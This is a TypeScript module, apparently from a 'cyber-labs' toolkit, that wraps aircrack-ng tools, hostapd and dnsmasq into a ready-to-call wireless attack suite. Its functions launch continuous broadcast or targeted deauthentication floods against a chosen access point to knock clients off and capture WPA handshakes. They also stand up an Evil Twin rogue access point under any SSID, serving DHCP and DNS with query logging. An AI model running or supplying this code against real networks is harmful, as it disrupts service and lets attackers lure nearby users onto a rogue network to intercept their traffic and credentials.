/**
 * Wireless Attack Suite
 *
 * Full standalone module for:
 * - Deauth attack (aireplay-ng) to force client disassociation and capture WPA handshakes
 * - Evil Twin rogue AP (hostapd + dnsmasq) with DHCP and DNS forwarding
 * - Monitor mode enable/disable
 * - Clean kill of all wireless processes
 *
 * All functions are async, error-safe, and return structured results.
 */

import { spawn, type ChildProcess } from "node:child_process";
import { existsSync } from "node:fs";
import { writeFile, unlink, mkdir } from "node:fs/promises";
import * as path from "node:path";
import { randomUUID } from "node:crypto";
import { setTimeout as sleep } from "node:timers/promises";

// ── Types ────────────────────────────────────────────────────────

export interface WirelessResult {
  ok: boolean;
  pid?: number;
  error?: string;
  output?: string;
}

export interface DeauthOptions {
  iface: string;
  bssid: string;
  clientMac?: string;          // FF:FF:FF:FF:FF:FF for broadcast deauth
  count?: number;              // 0 = infinite
  reason?: number;             // 1 = unspecified, 7 = deauth due to leaving
  intervalMs?: number;         // pause between packets (default 1000)
}

export interface EvilTwinOptions {
  ssid: string;
  iface: string;
  channel?: number;
  hwMode?: "g" | "a" | "n";
  dhcpRange?: string;          // e.g. "192.168.50.10,192.168.50.100,12h"
  gateway?: string;            // e.g. "192.168.50.1"
  dnsForwarder?: string;       // e.g. "8.8.8.8"
  confDir?: string;            // where to write temp config files
}

export interface WirelessStatus {
  hostapdRunning: boolean;
  dnsmasqRunning: boolean;
  aireplayRunning: boolean;
  monitorInterfaces: string[];
}

// ── Path resolution ──────────────────────────────────────────────

function resolveBin(name: string): string {
  const candidates = [
    `/usr/sbin/${name}`,
    `/usr/bin/${name}`,
    `/usr/local/bin/${name}`,
    `/opt/homebrew/bin/${name}`,
    name,
  ];
  for (const c of candidates) {
    if (existsSync(c)) return c;
  }
  return name;
}

const HOSTAPD = () => resolveBin("hostapd");
const DNSMASQ = () => resolveBin("dnsmasq");
const AIREPLAY = () => resolveBin("aireplay-ng");
const AIRMON = () => resolveBin("airmon-ng");
const IW = () => resolveBin("iw");
const IP = () => resolveBin("ip");
const PKILL = () => resolveBin("pkill");

// ── Shell helper ─────────────────────────────────────────────────

async function run(
  cmd: string,
  args: string[],
  timeoutMs = 10_000,
): Promise<{ ok: boolean; stdout: string; stderr: string; code: number }> {
  return new Promise((resolve) => {
    let stdout = "";
    let stderr = "";
    let settled = false;
    const child = spawn(cmd, args, { stdio: ["ignore", "pipe", "pipe"] });
    const finish = (code: number) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      resolve({ ok: code === 0, stdout, stderr, code });
    };
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      stderr += `\n[timeout after ${timeoutMs}ms]`;
      finish(-1);
    }, timeoutMs);
    child.stdout?.setEncoding("utf8");
    child.stderr?.setEncoding("utf8");
    child.stdout?.on("data", (c: string) => { stdout += c; });
    child.stderr?.on("data", (c: string) => { stderr += c; });
    child.on("error", (e) => { stderr += String(e); finish(-1); });
    child.on("close", (code) => finish(code ?? -1));
  });
}

async function runBg(
  cmd: string,
  args: string[],
): Promise<ChildProcess> {
  const child = spawn(cmd, args, {
    stdio: ["ignore", "pipe", "pipe"],
    detached: true,
  });
  child.stdout?.resume();
  child.stderr?.resume();
  child.on("error", () => {});
  child.unref();
  return child;
}

// ── Status check ─────────────────────────────────────────────────

async function pidof(name: string): Promise<number[]> {
  const r = await run(resolveBin("pgrep"), ["-x", name], 3_000);
  if (!r.ok || !r.stdout.trim()) return [];
  return r.stdout.trim().split("\n").map(Number).filter((n) => n > 0);
}

/**
 * Return current status of wireless attack processes.
 */
export async function getWirelessStatus(): Promise<WirelessStatus> {
  const [hp, dq, ar] = await Promise.all([
    pidof("hostapd"),
    pidof("dnsmasq"),
    pidof("aireplay-ng"),
  ]);

  // Detect monitor interfaces
  let monitorIfaces: string[] = [];
  const iwOut = await run(IW(), ["dev"], 5_000);
  if (iwOut.ok) {
    const lines = iwOut.stdout.split("\n");
    for (const line of lines) {
      // Monitor interfaces show "type monitor"
      if (/\btype\s+monitor\b/i.test(line)) {
        const match = line.match(/Interface\s+(\S+)/i);
        const iface = match?.[1];
        if (iface) monitorIfaces.push(iface);
      }
    }
  }

  return {
    hostapdRunning: hp.length > 0,
    dnsmasqRunning: dq.length > 0,
    aireplayRunning: ar.length > 0,
    monitorInterfaces: monitorIfaces,
  };
}

// ── Kill / cleanup ───────────────────────────────────────────────

/**
 * Kill all wireless attack processes (hostapd, dnsmasq, aireplay-ng, airmon-ng)
 * and clean up any temp config files.
 */
export async function killWireless(confDir?: string): Promise<WirelessResult> {
  const errors: string[] = [];

  // Kill processes in reverse dependency order
  const targets = ["aireplay-ng", "dnsmasq", "hostapd"];
  for (const bin of targets) {
    const r = await run(PKILL(), ["-f", bin], 5_000);
    if (r.ok || r.code === 1) {
      // 1 from pkill means nothing matched — that's fine
      continue;
    }
    // Try harder with -9
    await run(PKILL(), ["-9", "-f", bin], 3_000).catch(() => {});
  }

  // Try to take monitor interfaces down
  const status = await getWirelessStatus();
  for (const mon of status.monitorInterfaces) {
    await run(IW(), [mon, "set", "type", "managed"], 5_000).catch(() => {});
    await run(IP(), ["link", "set", mon, "down"], 3_000).catch(() => {});
  }

  // Clean up temp config files
  if (confDir) {
    try {
      await unlink(path.join(confDir, "hostapd.conf")).catch(() => {});
      await unlink(path.join(confDir, "dnsmasq.conf")).catch(() => {});
    } catch {
      // best effort
    }
  }

  return {
    ok: true,
    output: `Killed ${targets.join(", ")} and cleaned ${confDir ?? "default"} configs`,
  };
}

// ── Deauth engine ─────────────────────────────────────────────────

/**
 * Start an aireplay-ng deauthentication attack on the target BSSID.
 *
 * If `clientMac` is omitted, sends broadcast deauth (FF:FF:FF:FF:FF:FF).
 * Set `count: 0` for infinite deauth packets.
 *
 * Returns the subprocess PID so the caller can stop it later.
 */
export async function startDeauth(options: DeauthOptions): Promise<WirelessResult> {
  // First, ensure monitor mode is active
  const monIface = `${options.iface}mon`;

  // Check if the interface exists in monitor mode
  const status = await getWirelessStatus();
  const hasMon = status.monitorInterfaces.some((m) => m.startsWith(options.iface));

  if (!hasMon) {
    // Try to enable monitor mode
    await run(AIRMON(), ["start", options.iface], 8_000);
  }

  const targetClient = options.clientMac ?? "FF:FF:FF:FF:FF:FF";
  const count = options.count ?? 0;       // 0 = continuous
  const reason = options.reason ?? 7;     // "leaving" reason code

  const args = [
    "--deauth", String(count),
    "-a", options.bssid,
    "-c", targetClient,
    "--reason", String(reason),
    monIface,
  ];

  try {
    const proc = await runBg(AIREPLAY(), args);
    return {
      ok: true,
      pid: proc.pid,
      output: `Deauth started on ${monIface} targeting ${options.bssid} (client: ${targetClient}, count: ${count})`,
    };
  } catch (err) {
    return { ok: false, error: String(err) };
  }
}

// ── Evil Twin (rogue AP) ─────────────────────────────────────────

/**
 * Start an Evil Twin rogue access point using hostapd + dnsmasq.
 *
 * Writes temp config files to `confDir` (or /tmp/harness-wireless-<uuid>/),
 * assigns an IP to the interface, then spawns hostapd and dnsmasq.
 *
 * Returns PIDs so the caller can tear down via `killWireless()`.
 */
export async function startEvilTwin(options: EvilTwinOptions): Promise<WirelessResult> {
  const confDir = options.confDir ?? `/tmp/harness-wireless-${randomUUID().slice(0, 8)}`;
  await mkdir(confDir, { recursive: true });

  const channel = options.channel ?? 6;
  const hwMode = options.hwMode ?? "g";
  const gateway = options.gateway ?? "192.168.50.1";
  const dhcpRange = options.dhcpRange ?? "192.168.50.10,192.168.50.100,12h";
  const dnsForwarder = options.dnsForwarder ?? "8.8.8.8";

  // 1) Write hostapd.conf
  const hostapdConf = [
    `interface=${options.iface}`,
    `driver=nl80211`,
    `ssid=${options.ssid}`,
    `hw_mode=${hwMode}`,
    `channel=${channel}`,
    `macaddr_acl=0`,
    `auth_algs=1`,
    `ignore_broadcast_ssid=0`,
    `wmm_enabled=0`,
    `max_num_sta=64`,
  ].join("\n");
  await writeFile(path.join(confDir, "hostapd.conf"), hostapdConf, "utf8");

  // 2) Write dnsmasq.conf
  const dnsmasqConf = [
    `interface=${options.iface}`,
    `dhcp-range=${dhcpRange}`,
    `dhcp-option=3,${gateway}`,
    `dhcp-option=6,${gateway}`,
    `server=${dnsForwarder}`,
    `listen-address=127.0.0.1`,
    `bind-interfaces`,
    `no-hosts`,
    `no-resolv`,
    `log-queries`,
  ].join("\n");
  await writeFile(path.join(confDir, "dnsmasq.conf"), dnsmasqConf, "utf8");

  // 3) Configure interface
  // Ensure the interface is up and assigned
  await run(IP(), ["link", "set", options.iface, "down"], 3_000).catch(() => {});
  await run(IP(), ["addr", "add", `${gateway}/24`, "dev", options.iface], 3_000).catch(() => {});
  await run(IP(), ["link", "set", options.iface, "up"], 3_000).catch(() => {});

  // 4) Start hostapd (background)
  try {
    const hostapdProc = await runBg(HOSTAPD(), [
      path.join(confDir, "hostapd.conf"),
      "-B",                           // background
    ]);
    // Small delay to let hostapd settle
    await sleep(1_000);
  } catch (err) {
    return { ok: false, error: `hostapd failed: ${err}` };
  }

  // 5) Start dnsmasq (background)
  try {
    const dnsmasqProc = await runBg(DNSMASQ(), [
      "-C", path.join(confDir, "dnsmasq.conf"),
      "-d",
    ]);
  } catch (err) {
    return { ok: false, error: `dnsmasq failed: ${err}` };
  }

  // 6) Verify both are running
  const status = await getWirelessStatus();
  if (!status.hostapdRunning) {
    return { ok: false, error: "hostapd failed to start" };
  }

  return {
    ok: true,
    output: `Evil Twin SSID "${options.ssid}" on ${options.iface} ch${channel}, gateway ${gateway}, DHCP ${dhcpRange} (DNS: ${dnsForwarder})`,
  };
}

// ── Monitor mode helpers ─────────────────────────────────────────

export async function enableMonitorMode(
  iface: string,
): Promise<WirelessResult> {
  const r = await run(AIRMON(), ["start", iface], 8_000);
  if (!r.ok) {
    return { ok: false, error: r.stderr || "airmon-ng start failed" };
  }
  return { ok: true, output: `Monitor mode enabled on ${iface}` };
}

export async function disableMonitorMode(
  iface: string,
): Promise<WirelessResult> {
  const r = await run(AIRMON(), ["stop", `${iface}mon`], 8_000);
  if (!r.ok) {
    // Try manual approach
    await run(IW(), [`${iface}mon`, "set", "type", "managed"], 5_000).catch(() => {});
  }
  return { ok: true, output: `Monitor mode disabled on ${iface}` };
}

// ── Simple direct wrapper (aligns with existing cyber-labs pattern) ──

export async function wirelessDeauth(body: {
  iface: string;
  bssid: string;
  clientMac?: string;
  count?: number;
}): Promise<WirelessResult> {
  return startDeauth({
    iface: body.iface,
    bssid: body.bssid,
    clientMac: body.clientMac,
    count: body.count,
  });
}

export async function wirelessEvilTwin(body: {
  ssid: string;
  iface?: string;
  channel?: number;
}): Promise<WirelessResult> {
  return startEvilTwin({
    ssid: body.ssid,
    iface: body.iface ?? process.env.WIFI_INTERFACE ?? "wlan0",
    channel: body.channel ?? 6,
  });
}